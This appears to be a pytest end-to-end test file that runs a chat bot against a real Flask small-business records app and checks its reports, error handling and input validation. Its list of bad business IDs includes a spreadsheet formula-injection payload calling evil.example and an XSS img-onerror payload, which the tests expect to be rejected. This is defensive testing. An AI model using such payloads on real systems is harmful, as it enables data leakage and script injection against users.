"""End-to-end: the bot talking over HTTP to the REAL Flask app.
Skipped unless SL_APP_DIR points at the folder that contains the app's app.py, e.g.
    SL_APP_DIR=/path/to/repo python -m pytest tests/test_against_real_app.py -q
Records go to a temporary CSV and Google Sheets is switched off, so your real data is never touched."""
import os
import sys
import threading
from datetime import date, timedelta

import pytest
from werkzeug.serving import make_server

from bot.api_client import ApiClient
from bot.core import BotCore
from bot.store import Store

APP_DIR = os.getenv("SL_APP_DIR")
pytestmark = pytest.mark.skipif(not APP_DIR, reason="set SL_APP_DIR to the folder with the real app.py")


@pytest.fixture
def live(tmp_path, monkeypatch):
    sys.path.insert(0, APP_DIR)
    import app as flask_app
    from utils import file_utils
    csv_path = str(tmp_path / "records.csv")
    monkeypatch.setattr(file_utils, "DATA_FILE", csv_path)
    monkeypatch.setattr(file_utils, "_get_worksheet", lambda: None)
    try:                                   # load the risk model now so the first request is not slow
        from services import risk_service
        risk_service.get_model()
    except Exception:
        pass
    srv = make_server("127.0.0.1", 0, flask_app.create_app())
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    core = BotCore(Store(str(tmp_path / "bot.db")), ApiClient(f"http://127.0.0.1:{srv.server_port}", retries=1, backoff=0, timeout=(5, 120)))
    yield core, csv_path, f"http://127.0.0.1:{srv.server_port}"
    srv.shutdown()


def day(core, d, vals, cid=1):
    core.daily_prompt(cid, d)
    for v in vals:
        out = core.handle_text(cid, str(v), today=d)
    return out


def onboard(core, lang="1", bt="3", cid=1):
    core.handle_text(cid, "/start"); core.handle_text(cid, lang); core.handle_text(cid, "1"); core.handle_text(cid, bt)


def test_two_weeks_end_to_end(live):
    core, csv_path, _ = live
    onboard(core)
    w1, w2 = date(2026, 12, 6), date(2026, 12, 13)
    day(core, w1, (100, 90, 100, 4000))
    first = core.weekly_report(1, w1)
    assert "पुढच्या आठवड्यापासून" in first                      # first week: nothing to compare yet
    day(core, w2, (100, 55, 100, 5500))                          # sales fall, costs rise
    second = core.weekly_report(1, w2)
    assert "स्थिती:" in second and "लक्षात आले:" in second
    assert "नफा कमी झाला" in second and "खर्च वाढला" in second   # translated real warnings
    assert open(csv_path).read().count("tg_") == 2               # two records saved under a private id


def test_odd_numbers_never_crash(live):
    core, _, _ = live
    onboard(core, bt="1")
    d = date(2026, 12, 13)
    for vals in ((100, 0, 100, 0), (100, 1, 1, 10_000_000), (1, 1, 0, 0)):
        d += timedelta(days=7)
        day(core, d, vals)
        msg = core.weekly_report(1, d)
        assert isinstance(msg, str) and msg and "सुरक्षित" not in msg   # no "API problem" reply


def test_unknown_business_type_is_rejected_by_api_not_crashing_bot(live):
    core, _, url = live
    import requests
    r = requests.post(url + "/api/records", json=dict(business_id="x", business_type="papad",
                      quantity_produced=1, quantity_sold=1, selling_price=1, expenses=1))
    assert r.status_code == 400


@pytest.mark.parametrize("body", ["[1,2]", "null", "hello", ""])
def test_malformed_body_is_a_4xx_not_a_500(live, body):
    import requests
    _, _, url = live
    r = requests.post(url + "/api/records", data=body, headers={"Content-Type": "application/json"})
    assert 400 <= r.status_code < 500


BAD_IDS = ['=IMPORTDATA("http://evil.example/"&A2)', "<img src=x onerror=alert(1)>", "@SUM(1)", "a" * 81, "x;y", "x/y"]
GOOD_IDS = ["u_" + "ab12" * 16, "9876543210", "+91 98765 43210", "(022) 555-1234", "tg_0123456789abcdef0123", "shop-1_a.b"]


@pytest.mark.parametrize("bad", BAD_IDS)
def test_dangerous_business_ids_are_rejected_everywhere(live, bad):
    import requests
    _, csv_path, url = live
    rec = dict(business_id=bad, business_type="Papad", quantity_produced=1, quantity_sold=1, selling_price=1, expenses=1)
    assert requests.post(url + "/api/records", json=rec).status_code == 400
    assert requests.get(url + "/api/records", params={"business_id": bad}).status_code == 400
    assert requests.get(url + "/api/risk-assessment", params={"business_id": bad}).status_code == 400
    assert requests.post(url + "/api/reset", json={"business_id": bad}).status_code == 400
    assert requests.post(url + "/api/sample-data", json={"business_id": bad, "scenario": "stable"}).status_code == 400
    assert requests.post(url + "/api/ocr", data={"business_id": bad}, files={"file": ("a.png", b"x")}).status_code == 400
    assert not os.path.exists(csv_path) or bad not in open(csv_path, encoding="utf-8").read()


@pytest.mark.parametrize("good", GOOD_IDS)
def test_normal_business_ids_still_work(live, good):
    import requests
    _, _, url = live
    rec = dict(business_id=good, business_type="Papad", quantity_produced=10, quantity_sold=8, selling_price=10, expenses=50)
    assert requests.post(url + "/api/records", json=rec).status_code == 200
    assert requests.get(url + "/api/records", params={"business_id": good}).status_code == 200
